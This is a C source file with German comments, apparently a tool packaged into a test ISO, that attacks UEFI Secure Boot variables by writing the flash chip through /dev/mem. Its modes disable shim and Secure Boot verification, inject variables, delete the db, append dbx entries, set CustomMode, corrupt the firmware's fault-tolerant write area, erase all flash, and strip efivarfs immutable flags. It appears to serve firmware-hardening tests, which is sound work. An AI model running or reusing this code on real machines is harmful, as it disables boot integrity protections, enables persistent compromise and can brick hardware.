// Angriff auf die UEFI-Einstellungen aus dem Gastsystem: beschreibt den Flash-Baustein an der Firmware vorbei, so wie es ein Angreifer mit vollen Rechten könnte. Kommt mit mktpmos.sh in die Test-ISO.
// nvangriff a: schaltet die Prüfung von shim ab und schmuggelt Variablen ein   c: legt Variablen der Firmware doppelt an und beschreibt ihren Hilfsbereich   x: löscht db   d: ergänzt dbx   e: zerstört alles   l: listet
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <linux/fs.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
struct var{uint16_t id;uint8_t st,r0;uint32_t attr;uint64_t mono;uint8_t time[16];uint32_t key,nn,nd;uint8_t guid[16];}__attribute__((packed));
static volatile uint8_t*F;static uint8_t c[0x84000];
static void put(uint32_t o,const void*b,uint32_t n){for(uint32_t i=0;i<n;i++){F[o+i]=0x40;F[o+i]=((const uint8_t*)b)[i];}F[0]=0xFF;}
static void lies(void){for(uint32_t i=0;i<sizeof c;i+=4)*(uint32_t*)(c+i)=*(volatile uint32_t*)(F+i);}
static struct var*next(uint32_t*o){struct var*q=(void*)(c+*o);if(*o>0x3F000||q->id!=0x55AA)return 0;*o+=(60+q->nn+q->nd+3)&~3u;return q;}
static void name(const struct var*q,char*t){uint32_t i=0;for(;i<q->nn/2&&i<40;i++)t[i]=((uint8_t*)(q+1))[i*2];t[i]=0;}
static void neu(const char*n,const uint8_t*g,uint32_t attr,const void*d,uint32_t l){uint32_t o=0x64;while(next(&o));uint8_t b[9000]={0};struct var*q=(void*)b;q->id=0x55AA;q->st=0x3F;q->attr=attr;q->nn=strlen(n)*2+2;q->nd=l;memcpy(q->guid,g,16);
  for(uint32_t i=0;n[i];i++)b[60+i*2]=n[i];
  memcpy(b+60+q->nn,d,l);put(o,b,60+q->nn+l);lies();}
static const uint8_t SHIM[16]={0x50,0xAB,0x5D,0x60,0x46,0xE0,0x00,0x43,0xAB,0xB6,0x3D,0xD8,0x10,0xDD,0x8B,0x23},CUSTOM[16]={0x0C,0xEC,0x76,0xC0,0x28,0x70,0x99,0x43,0xA0,0x72,0x71,0xEE,0x5C,0x44,0x8B,0x9F};
int main(int argc,char**argv){if(argc>2){for(int i=2,z;i<argc;i++){z=0;ioctl(open(argv[i],O_RDONLY),FS_IOC_SETFLAGS,&z);}return 0;}      // i Datei ...: hebt den Löschschutz von efivarfs auf
  int f=open("/dev/mem",O_RDWR|O_SYNC);F=mmap(0,sizeof c,PROT_READ|PROT_WRITE,MAP_SHARED,f,0xFFC00000);if(f<0||F==MAP_FAILED){perror("mem");return 1;}
  char t[64];uint32_t o=0x64,p;struct var*q;lies();char m=argc>1?*argv[1]:'l';
  if(m=='l'){while((q=next(&o)))if(q->st==0x3F){name(q,t);printf("%s:%x:%u ",t,q->attr,q->nd);}puts("");return 0;}
  if(m=='e'){for(uint32_t b=0;b<0x84000;b+=4096){F[b]=0x20;F[b]=0xD0;}F[0]=0xFF;puts("ALLES GELOESCHT");return 0;}
  while(p=o,(q=next(&o)))if(q->st==0x3F){name(q,t);uint8_t z=0;
    if(m=='x'&&!strcmp(t,"db")){z=0x3C;put(p+2,&z,1);puts("DB GELOESCHT");}if(m=='a'&&!strcmp(t,"SecureBootEnable"))put(p+60+q->nn,&z,1);
    if(m=='d'&&!strcmp(t,"dbx")){static struct var n;static uint8_t b[60000];n=*q;memcpy(b,(uint8_t*)(q+1)+q->nn,q->nd);uint8_t l[76]={0x26,0x16,0xC4,0xC1,0x4C,0x50,0x92,0x40,0xAC,0xA9,0x41,0xF9,0x36,0x93,0x43,0x28,76,0,0,0,0,0,0,0,48};memset(l+44,0x77,32);
      memcpy(b+q->nd,l,76);z=0x3C;put(p+2,&z,1);uint32_t e=0x64;while(next(&e));n.nd+=76;put(e,&n,60);put(e+60,"d\0b\0x\0\0",8);put(e+68,b,n.nd);puts("SPERRLISTE ERGAENZT");return 0;}}
  if(m=='a'){uint8_t one=1;neu("MokSBState",SHIM,3,&one,1);neu("KvBoese",SHIM,3,"boese",5);puts("ANGRIFF FERTIG");}
  if(m=='c'){uint8_t one=1;neu("CustomMode",CUSTOM,7,&one,1);
    // Hilfsbereich der Firmware, aus dem sie nach einem Stromausfall unterbrochene Schreibvorgänge nachholt
    static uint8_t s[0x40000];memcpy(s,c,sizeof s);for(uint32_t b=0x42000;b<0x44000;b++)if(c[b]!=s[b-0x42000]){put(b,s+b-0x42000,1);}
    puts("FIRMWARE GESTOERT");}
  return 0;}
